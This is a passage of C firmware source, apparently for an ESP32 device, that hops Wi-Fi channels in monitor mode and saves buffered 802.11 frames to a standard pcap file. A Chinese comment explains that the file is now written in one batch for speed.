    out->captured = S.pcap_total;
}

/** Hop for the UI when the monitor page is visible. */
void div_mon_tick(void)
{
    if (!S.mon_run) return;
    hop_channel(300);
}

/* PCAP global header + per-frame record */
static void put_le32(uint8_t *p, uint32_t v)
{
    p[0] = (uint8_t)v; p[1] = (uint8_t)(v >> 8);
    p[2] = (uint8_t)(v >> 16); p[3] = (uint8_t)(v >> 24);
}

bool div_mon_save_pcap(char *path, size_t path_len)
{
    if (!div_store_init()) return false;
    if (S.pcap_buf == NULL) return false;

    static int seq;
    snprintf(path, path_len, DIV_STORE_ROOT "/captures/pcap_%04d.pcap", ++seq);

    uint8_t gh[24];
    put_le32(gh + 0, 0xa1b2c3d4);
    gh[4] = 2; gh[5] = 0; gh[6] = 4; gh[7] = 0;
    put_le32(gh + 8, 0);
    put_le32(gh + 12, 0);
    put_le32(gh + 16, 65535);
    put_le32(gh + 20, 105);           /* DLT_IEEE802_11 */

    if (!div_store_write(path, gh, sizeof(gh), false)) return false;

    uint8_t rec[16];
    int n = S.pcap_n;
    int start = (S.pcap_total > (uint32_t)PCAP_FRAMES) ? S.pcap_n : 0;
    int count = (S.pcap_total < (uint32_t)PCAP_FRAMES) ? n : PCAP_FRAMES;

    /* 一次性打开再批量写：原来每帧调用两次 div_store_write，
     * 192 帧就是 384 次 fopen/fclose，光文件系统开销就够卡几秒。 */
    void *fh = div_store_open(path, "ab");
    if (fh == NULL) {
        ESP_LOGW(TAG, "pcap reopen failed");
        return false;
    }
    bool ok = true;
    for (int i = 0; i < count && ok; i++) {
        int slot = (start + i) % PCAP_FRAMES;
        uint16_t len = S.pcap_len[slot];
        if (len == 0) continue;
        put_le32(rec + 0, 0);
        put_le32(rec + 4, 0);
        put_le32(rec + 8, len);
        put_le32(rec + 12, len);
        ok = div_store_put(fh, rec, sizeof(rec)) &&
             div_store_put(fh, S.pcap_buf + (size_t)slot * PCAP_SNAPLEN, len);
    }
    div_store_close(fh);
    if (!ok) return false;

    ESP_LOGI(TAG, "pcap saved: %d frames", count);
    return true;
}
